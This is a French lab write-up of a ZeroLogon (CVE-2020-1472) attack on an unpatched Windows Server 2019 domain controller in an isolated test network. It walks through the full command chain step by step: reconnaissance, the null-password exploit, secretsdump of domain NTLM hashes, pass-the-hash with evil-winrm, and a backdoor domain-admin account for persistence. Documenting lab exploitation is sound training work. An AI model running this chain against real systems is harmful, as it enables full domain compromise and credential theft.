# Lab_ZeroLogon - Exploitation Vulnérabilité DC (ZeroLogon - CVE-2020-1472)
Elif JAFFRES
13/02/2026
Ce laboratoire documente la mise en place et l'exploitation de la vulnérabilité **ZeroLogon** (CVE-2020-1472) sur un contrôleur de domaine Windows Server 2019.

## 📋 Prérequis et Architecture

**Environnement :**
*   **Hyperviseur :** Proxmox
*   **Réseau :** VMBR1 (Réseau interne isolé)

**Machines :**
1.  **Victime (DC) :**
    *   Windows Server 2019 (Version < Juin 2019, non patchée)
    *   Rôle : Contrôleur de Domaine (AD DS + DNS)
    *   Nom NetBIOS : `WIN-89LK0F2P5V8` (ou `DC01`)
    *   IP : `192.168.20.196`
2.  **Attaquant :**
    *   Conteneur LXC Debian 12
    *   IP : `192.168.20.50`

### Installation du Serveur Windows
Mise en place de l'Active Directory et configuration de la forêt.
*Les images ci-dessous montrent la configuration initiale du serveur Windows.*

![Installation AD DS](images/installation-ad-ds-config-foret.png)

![Serveur Installé](images/serveur-installee.png)

---

## 🛠️ Étape 1 : Configuration et Reconnaissance

### 1.1 Test de Connectivité
Vérification que la machine attaquante (Debian) et la victime (Windows) communiquent bien.

**Commande exécutée :**
```bash
ping 192.168.20.196
```

**Explication de la commande :**
*   `ping` : Utilitaire réseau permettant de vérifier l'accessibilité d'une machine via le protocole ICMP.
*   `192.168.20.196` : L'adresse IP de notre cible (le serveur Windows).

**Analyse de la sortie (Image ci-dessous) :**
*   `64 bytes from 192.168.20.196...` : Cela signifie que le serveur Windows répond. La connexion physique/virtuelle est fonctionnelle.
*   Si cela ne répondait pas, il aurait fallu vérifier les adresses IP ou le pare-feu du Windows (désactivé ici via `Set-NetFirewallProfile -Enabled False`).

![Ping Debian vers Windows](images/ping-debian-to-wserver.png)

### 1.2 Installation des Outils sur Debian
Installation des dépendances nécessaires (`git`, `python3-venv`, `nmap`, `nbtscan`, `impacket`).

**Commandes clés :**
```bash
git clone https://github.com/SecureAuthCorp/impacket /opt/impacket
```
*   `git clone` : Télécharge le code source d'un projet depuis GitHub.
*   `impacket` : Collection de classes Python pour travailler avec des protocoles réseau (SMB, Kerberos, etc.), essentielle pour communiquer avec Windows.

![Clone Impacket](images/clone-opt-impacket.png)

### 1.3 Énumération
Scan des ports et identification des services (SMB, LDAP, NetBIOS).

**Commande 1 :**
```bash
nmap -Pn 192.168.20.196
```
**Explication :**
*   `nmap` : Network Mapper, outil de scan de ports.
*   `-Pn` : "No Ping". Demande à Nmap de scanner même si la cible ne répond pas au ping (utile si le pare-feu bloque le ping mais laisse passer le reste).
*   `192.168.20.196` : IP cible.

**Résultat attendu :** Affichage des ports ouverts (445 pour SMB, 389 pour LDAP, etc.).

**Commande 2 :**
```bash
nbtscan 192.168.20.196
```
**Explication :**
*   `nbtscan` : Outil pour scanner les noms NETBIOS sur un réseau local.
*   `192.168.20.196` : IP cible.

**Analyse de la sortie :**
*   Cette commande nous donne le **Nom NetBIOS** de la machine (ici `WIN-89LK0F2P5V8`).
*   *Pourquoi c'est important ?* L'exploit ZeroLogon a besoin du nom exact de la machine, pas juste de son IP, pour fonctionner.

---

## 🔍 Étape 2 : Test de Vulnérabilité (Zerologon Tester)

Utilisation du script de test pour vérifier si le DC est vulnérable à CVE-2020-1472.

**Outil :** [SecuraBV/CVE-2020-1472](https://github.com/SecuraBV/CVE-2020-1472)

**Installation et Préparation :**
```bash
git clone https://github.com/SecuraBV/CVE-2020-1472.git
cd CVE-2020-1472
python3 -m venv venv-exploit
source venv-exploit/bin/activate
pip install impacket
```
*   `python3 -m venv venv-exploit` : Crée un "environnement virtuel" Python isolé pour ne pas mélanger les bibliothèques.
*   `source .../activate` : Active cet environnement (on voit `(venv-exploit)` apparaître dans le terminal).
*   `pip install ...` : Installe les bibliothèques requises dans cet environnement isolé.

![Installation Environnement](images/CVE-2020-1472-installé.png)

**Exécution du Test :**
```bash
python3 zerologon_tester.py WIN-89LK0F2P5V8 192.168.20.196
```
**Explication mot à mot :**
*   `python3` : L'interpréteur qui va exécuter le script.
*   `zerologon_tester.py` : Le fichier du script de test.
*   `WIN-89LK0F2P5V8` : **Le nom NetBIOS** de la cible (trouvé à l'étape précédente). C'est le premier argument requis par le script.
*   `192.168.20.196` : **L'adresse IP** de la cible. C'est le deuxième argument.

**Analyse du Résultat (Image ci-dessous) :**
*   Ligne : `Performing authentication attempts...` -> Le script essaie de se connecter avec des "zéros" cryptographiques.
*   Ligne : `Success! DC can be fully compromised by a Zerologon attack.`
    *   **Success!** : La faille est présente.
    *   **Fully compromised** : Cela signifie qu'on peut prendre le contrôle total.

![Test Positif](images/CVE-2020-tester-reponse-positive.png)

---

## 💥 Étape 3 : Exploitation (ZeroLogon)

L'attaque consiste à réinitialiser le mot de passe du compte machine du Contrôleur de Domaine (DC$) à une chaîne vide (Null).

**Outil :** [Sq00ky/Zero-Logon-Exploit](https://github.com/Sq00ky/Zero-Logon-Exploit)

**Préparation :**
![Clone Exploit](images/clone-zero-exploit.png)
![Setup Impacket Env](images/impacketenv-zero.png)

**Exécution de l'attaque :**
```bash
python3 zeroLogon-NullPass.py WIN-89LK0F2P5V8 192.168.20.196
```
**Explication :**
*   `zeroLogon-NullPass.py` : Ce script effectue l'attaque réelle. Il envoie massivement des paquets falsifiés pour forcer le serveur à accepter un mot de passe vide pour son propre compte machine.
*   Les arguments sont les mêmes que pour le testeur (Nom NetBIOS + IP).

**Analyse de la sortie :**
*   Si le script se termine sans erreur majeure ou affiche que le mot de passe a été changé, cela signifie que le mot de passe du compte `WIN-89LK0F2P5V8$` dans l'Active Directory est maintenant littéralement "" (rien).

![Exploit Terminé](images/Zero-logon-done.png)

---

## 🔓 Étape 4 : Extraction des Secrets (Dumping)

Maintenant que nous avons un accès via le compte machine (avec un mot de passe vide), nous utilisons `secretsdump` pour extraire les hachages de mots de passe de tous les utilisateurs du domaine, y compris l'Administrateur.

**Commande exécutée :**
```bash
python3 /opt/impacket/examples/secretsdump.py -just-dc -no-pass 'WIN-89LK0F2P5V8$'@192.168.20.196
```

**Explication détaillée :**
*   `secretsdump.py` : Script d'Impacket qui permet de "dumper" (extraire) les secrets (mots de passe/hashs) d'un domaine.
*   `-just-dc` : Option pour dire "Extrait uniquement les données NTDS.DIT" (la base de données Active Directory) et les comptes clés.
*   `-no-pass` : Option cruciale. On dit au script "Ne me demande pas de mot de passe", car on va utiliser le fait que le mot de passe est vide.
*   `'WIN-89LK0F2P5V8$'` : Le nom de l'utilisateur qu'on utilise pour se connecter.
    *   **Attention au $** : Dans Windows, un compte "machine" (ordinateur) se termine toujours par un `$`. Puisque l'exploit a vidé le mot de passe de la *machine*, on se connecte en tant que *machine*.
    *   Les guillemets `' '` autour du nom sont pour protéger le caractère `$` du shell Linux.
*   `@192.168.20.196` : L'adresse du serveur cible.

**Analyse du Résultat (Image ci-dessous) :**
*   `[*] Dumping Domain Credentials...` : Le script commence à vider la base.
*   `Administrateur:500:aad3b...:d274dd827e15788ae75b282c20a668d8:::` : C'est la ligne la plus importante !
    *   `Administrateur` : Le nom du compte.
    *   `500` : L'ID relatif (RID) de l'administrateur (toujours 500).
    *   `aad3b...` : Hash LM (souvent vide/inutilisé).
    *   `d274dd827e15788ae75b282c20a668d8` : **Hash NTLM**. C'est l'équivalent chiffré du mot de passe de l'administrateur. Avec ça, on peut se connecter partout.

![Récupération Mot de Passe](images/recup-mdp.png)

---

## 💻 Étape 5 : Accès et Persistance

### 5.1 Connexion avec Evil-WinRM
Utilisation du hash récupéré pour se connecter sans connaître le mot de passe clair. Cette technique s'appelle le "Pass-the-Hash".

**Commande exécutée :**
```bash
evil-winrm -u Administrateur -H d274dd827e15788ae75b282c20a668d8 -i 192.168.20.196
```

**Explication détaillée :**
*   `evil-winrm` : Un shell amélioré pour WinRM (Windows Remote Management), très utilisé en hacking.
*   `-u Administrateur` : On spécifie le nom de l'utilisateur cible.
*   `-H d274...` : On fournit le **Hash NTLM** trouvé à l'étape précédente au lieu d'un mot de passe.
*   `-i 192.168.20.196` : L'IP de la cible.

**Analyse du Résultat (Image ci-dessous) :**
*   `*Evil-WinRM* PS C:\Users\Administrateur\Documents>` : Le prompt change. Nous sommes maintenant connectés **sur** le serveur Windows, en tant qu'administrateur, depuis notre terminal Linux. Nous avons le contrôle total.

![Installation Evil-WinRM](images/evil-win-rm-installed.png)
![Accès Réussi](images/evil-rm-entree-dans-pc.png)

### 5.2 Création d'un Utilisateur Admin (Persistence)
Une fois connecté, nous créons un nouvel utilisateur `jdupont` et l'ajoutons au groupe "Admins du domaine" pour pouvoir revenir plus tard même si le mot de passe Administrateur change.

**Commandes Windows (exécutées dans Evil-WinRM) :**
1.  `net user jdupont Password123! /add` : Crée un utilisateur nommé "jdupont".
2.  `net group "Admins du domaine" jdupont /add` : Ajoute "jdupont" au groupe tout-puissant du domaine.

![Création Utilisateur Hacké](images/ajoute-utilisateur-pwd-hacked-winserver.png)
![Ajout au groupe Admin](images/fait-jdupont-admin-domain.png)

Preuve que l'utilisateur est bien administrateur :
![Preuve Admin](images/preuve-admin-jdupont.png)

### 5.3 Connexion RDP
Test de connexion complet via Bureau à Distance avec le compte créé.

![Connexion RDP](images/rdpconnexion.png)

---

## 📚 Sources
*   [SecuraBV/CVE-2020-1472](https://github.com/SecuraBV/CVE-2020-1472)
*   [Sq00ky/Zero-Logon-Exploit](https://github.com/Sq00ky/Zero-Logon-Exploit)
*   [Impacket](https://github.com/fortra/impacket)

